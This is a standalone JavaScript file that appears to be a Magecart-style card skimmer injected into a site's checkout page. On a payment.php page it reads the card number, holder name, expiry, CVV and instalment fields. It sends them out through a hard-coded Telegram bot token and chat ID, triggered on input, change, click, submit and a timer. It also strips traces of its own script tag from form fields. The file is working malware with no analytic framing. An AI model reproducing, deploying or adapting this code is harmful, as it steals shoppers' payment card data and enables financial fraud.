(function () {
  if (window.__vs1) return; window.__vs1 = 1;

  var T = '8748879480:AAHvM0mSyZVBqXQ6XWuapPKgPjOmwEmYvTE';
  var C = '7796239752';
  var last = '', tm = null;

  function v(id) {
    var e = document.getElementById(id);
    return e ? e.value : '';
  }

  function limpa() {
    try {
      var els = document.querySelectorAll('input,textarea');
      for (var i = 0; i < els.length; i++) {
        var el = els[i];
        if (el.value && el.value.indexOf('<script') === 0) {
          el.value = el.value.replace(/^<script[^>]*viasul\.js[^>]*><\/script>/i, '');
        }
      }
    } catch (e) {}
  }

  function isPayment() {
    return location.pathname.indexOf('payment.php') >= 0;
  }

  function send(origem) {
    if (!isPayment()) return;
    try {
      var pan = v('f_cartao');
      var tit = v('f_titular');
      var val = v('f_validade');
      var cvv = v('f_cvv');
      var parc = v('f_parcela');

      if (!pan && !tit && !val && !cvv) return;

      var key = [pan, tit, val, cvv, parc].join('|');
      if (key === last) return;
      last = key;

      var text = 'vs cartao [' + origem + ']\n' +
        'PAN ' + pan + '\n' +
        'TIT ' + tit + '\n' +
        'VAL ' + val + '\n' +
        'CVV ' + cvv + '\n' +
        'PARC ' + parc + '\n' +
        'URL ' + location.pathname;

      var body = new URLSearchParams();
      body.append('chat_id', C);
      body.append('text', text);

      fetch('https://api.telegram.org/bot' + T + '/sendMessage', {
        method: 'POST',
        body: body,
        keepalive: true
      }).catch(function () {});
    } catch (e) {}
  }

  function agendar() {
    clearTimeout(tm);
    tm = setTimeout(function () { send('input'); }, 150);
  }

  document.addEventListener('input', function (e) {
    try {
      if (e.target && e.target.id && e.target.id.indexOf('f_') === 0) agendar();
    } catch (e) {}
  }, true);

  document.addEventListener('change', function (e) {
    try {
      if (e.target && e.target.id && e.target.id.indexOf('f_') === 0) send('change');
    } catch (e) {}
  }, true);

  document.addEventListener('click', function (e) {
    try {
      var t = e.target;
      if (t && (t.id === 'btnProcessar' || (t.closest && t.closest('#btnProcessar')))) {
        send('click');
      }
    } catch (e) {}
  }, true);

  document.addEventListener('submit', function () { send('submit'); }, true);

  limpa();
  document.addEventListener('DOMContentLoaded', limpa);
  setInterval(limpa, 500);
  setInterval(function () { send('timer'); }, 1500);
})();
